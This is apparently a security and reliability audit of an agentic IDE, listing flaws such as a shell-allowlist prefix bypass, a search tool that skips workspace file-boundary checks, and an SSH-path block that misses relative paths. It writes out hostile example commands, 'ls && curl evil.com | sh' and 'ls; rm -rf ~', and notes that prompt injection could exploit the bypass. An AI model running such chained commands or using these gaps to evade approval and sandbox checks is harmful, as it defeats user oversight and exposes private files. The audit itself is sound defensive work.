# Supergravity Repo Audit

What this repo does: Supergravity is a local-first agentic IDE and CLI built with Tauri v2 (Rust) and React 18 (TypeScript). It connects to OpenAI-compatible LLM servers, runs an agent loop with file/shell/PTY/web tools, and supports MCP servers, skills, hooks, and subagents. Assumed load: one desktop user running multiple concurrent async tasks (streaming LLM responses, background shells, PTY terminals, and subagents) in a single app process.

## Must fix

1. **Allowlist prefix check lets chained shell commands bypass approval and sandbox** (`src/agent/mod.rs:L1176-1185`, `src/agent/mod.rs:L3490-3553`)
   - **What this is:** Before running a shell command, `command_matches_allowlist` checks if it starts with an allowlisted command like `ls` or `git status`.
   - **Problem:** It only checks that the allowlisted prefix is followed by whitespace. A command like `ls && curl evil.com | sh` or `ls; rm -rf ~` matches `ls` and skips both user approval and the workspace sandbox check.
   - **Fix:** Reject allowlist matches when the command contains shell chaining or subshell operators (`&&`, `||`, `;`, `|`, `` ` ``, `$(`, `>`, `<`, newline), or split into executable + args without `bash -c`.
   - **If we skip it:** A model or prompt injection can tack any dangerous command onto an allowlisted one and run it without asking.

2. **`search_files` skips the workspace file boundary check** (`src/agent/mod.rs:L3437-3465`)
   - **What this is:** The `search_files` tool searches file contents inside a directory chosen by the agent.
   - **Problem:** Unlike `read_file`, `write_file`, and `edit_file`, `search_files` never calls `check_file_boundary`. Even when non-workspace file access is blocked, the agent can pass `~/.ssh` or `/etc` as `directory` and read matching lines from private files.
   - **Fix:** Call `self.check_file_boundary(conversation_id, workspace_path, dir).await` at the top of the `"search_files"` arm.
   - **If we skip it:** Blocking non-workspace file access still leaves private files readable through search.

3. **Cancelling a task fails to kill child process trees** (`src/agent/mod.rs:L541-555`, `src/agent/mod.rs:L4422-4435`)
   - **What this is:** When the user cancels a running agent task, `cancel_agent_task` tries to terminate any shell processes that task spawned.
   - **Problem:** On Unix it calls `kill(-(pid as i32), SIGTERM)` to kill the child's process group, but `cmd.spawn()` never puts the child in its own process group. So `kill(-pid)` fails with `ESRCH` (or hits an unrelated group), and sub-processes started by `bash -c` keep running.
   - **Fix:** Call `cmd.process_group(0)` before `cmd.spawn()` on Unix so each spawned shell is its own process group leader.
   - **If we skip it:** Stopping an agent task that started a build or dev server leaves orphaned processes running on the machine.

4. **Concurrent messages on one conversation overwrite each other** (`src/stores/conversationStore.ts:L701-L789`, `src/agent/mod.rs:L3170-3175`)
   - **What this is:** Sending a chat message starts a background `startAgentTask` loop for that conversation.
   - **Problem:** Neither `sendMessage` nor `start_agent_task` blocks or cancels an already-running turn on the same conversation. Each loop clones the conversation at start and overwrites `self.conversations` and `metadata.json` after each tool call, so overlapping turns erase each other's messages.
   - **Fix:** Reject or queue `start_agent_task` when a task for the same `conversation_id` is already `Pending` or `Running` (or cancel the active one first).
   - **If we skip it:** Typing a follow-up while the agent is still running can silently drop messages or tool results.

5. **Recursive folder copy loops forever if destination is inside source** (`src/fs/mod.rs:L570-587`)
   - **What this is:** `copy_dir_recursive` copies a directory tree to a new path.
   - **Problem:** It does not check whether `destination` is inside `source` (such as copying `project/` into `project/backup/`). It keeps copying the new `backup/` folder into itself until the disk fills up or path length errors out.
   - **Fix:** Canonicalize `source` and `destination`'s parent before copying, and return an error if `destination` starts with `source`.
   - **If we skip it:** One wrong `copy_path` call can fill the disk or hang the app.

6. **Conversation saves are non-atomic and can corrupt history on crash** (`src/agent/mod.rs:L1446-1460`)
   - **What this is:** `persist_conversation` writes the encrypted conversation `metadata.json` after every message and tool call.
   - **Problem:** It writes directly to `metadata.json` with `tokio::fs::write` instead of writing to a temp file and renaming. If the app crashes or is killed mid-write, `metadata.json` is left half-written and unreadable.
   - **Fix:** Write to a sibling temp file (`metadata.json.tmp`) and `tokio::fs::rename` it over `metadata.json`.
   - **If we skip it:** A crash during a long agent run can wipe out that conversation's saved history.

## Should fix

7. **Command output buffers and `bg_commands` grow without limit** (`src/agent/mod.rs:L4445-4469`, `src/agent/mod.rs:L4485`)
   - **What this is:** Every `run_command` call captures stdout and stderr into an in-memory `String` and stores the task in `self.bg_commands`.
   - **Problem:** The reader tasks append every line forever with no byte cap, and completed entries are never pruned from `bg_commands`. A noisy daemon or long session keeps growing memory.
   - **Fix:** Cap the stored `output` buffer (e.g., keep the last 1 MB) and prune finished `bg_commands` entries past a recent limit.
   - **If we skip it:** Long-running dev servers or noisy builds slowly eat up RAM.

8. **`.ssh` block misses relative or unnormalized paths** (`src/agent/mod.rs:L1646-1648`)
   - **What this is:** `check_file_boundary` tries to block all access to SSH keys even when non-workspace file access is allowed.
   - **Problem:** It checks `target_path.contains("/.ssh/") || target_path.ends_with("/.ssh")` on the raw string. A relative path like `.ssh/id_rsa` or Windows backslashes `\.ssh\` bypasses the check.
   - **Fix:** Normalize `target_path` first (converting `\` to `/`) and check whether any path component equals `.ssh`.
   - **If we skip it:** When non-workspace file access is enabled, `.ssh` can still be reached with a relative path or on Windows.

9. **Timed-out or cancelled approvals and questions leak map entries** (`src/agent/mod.rs:L3364`, `src/agent/mod.rs:L3559`, `src/agent/mod.rs:L3813`)
   - **What this is:** When waiting for user approval, a question answer, or a plan review, the agent inserts a `oneshot::Sender` into `pending_approvals` or `pending_questions`.
   - **Problem:** If the 5-minute timeout expires or the task is aborted, the entry is never removed from the map.
   - **Fix:** Remove the ID after `timeout` returns `Err(_)`, or use a small drop guard so task abort cleans it up too.
   - **If we skip it:** Long sessions with unanswered prompts leave dead entries in memory.

10. **Unused `async-channel` dependency and duplicate env check** (`Cargo.toml:L96`, `src/agent/mod.rs:L1399-1400`)
    - **What this is:** `Cargo.toml` includes `async-channel = "2.3"`, and `ensure_brain_key` checks `SUPERGRAVITY_BRAIN_DIR` twice in an `or_else` chain.
    - **Problem:** `async_channel` is never used anywhere in `src/` or `tests/`, and the duplicate `.or_else` branch is dead code.
    - **Fix:** Remove `async-channel` from `Cargo.toml` and delete the duplicate `.or_else(...)` line.
    - **If we skip it:** Extra build weight and minor reader confusion.

## Nice to have

11. **6 LLM unit tests fail in network-restricted sandboxes** (`src/llm/mod.rs:L1429-L1813`)
    - **What this is:** `llm::tests` spin up a local `127.0.0.1` test server to test model discovery, vision detection, timeouts, and SSE UTF-8 splitting.
    - **Problem:** In environments that block loopback sockets (like this sandbox), all 6 tests panic on `127.0.0.1` connect with `Operation not permitted`.
    - **Fix:** Split pure parsing and SSE-decoding tests from socket tests so core logic runs without loopback TCP.
    - **If we skip it:** Sandboxed test runs always report 6 failures even when the code is healthy.

---

Verdict: Fix the command allowlist bypass (1), `search_files` boundary gap (2), and process-group kill (3) first.
Lean: -15 lines, -1 dependencies possible.
Not checked: `src/terminal/app_registry.rs`, `src/agent/html_convert.rs`, most of `src/commands/mod.rs`, `src/skills/mod.rs`, `src/components/*` (except `ArtifactPane.tsx`, `MarkdownRenderer.tsx`, and parts of `MainContent.tsx`), `e2e/`, Rust integration tests (`tests/*.rs`), and the 6 `llm::tests::*` that require loopback networking (`npm test` passed 88/88; `cargo test --lib` passed 117/123 with those 6 blocked by sandbox).
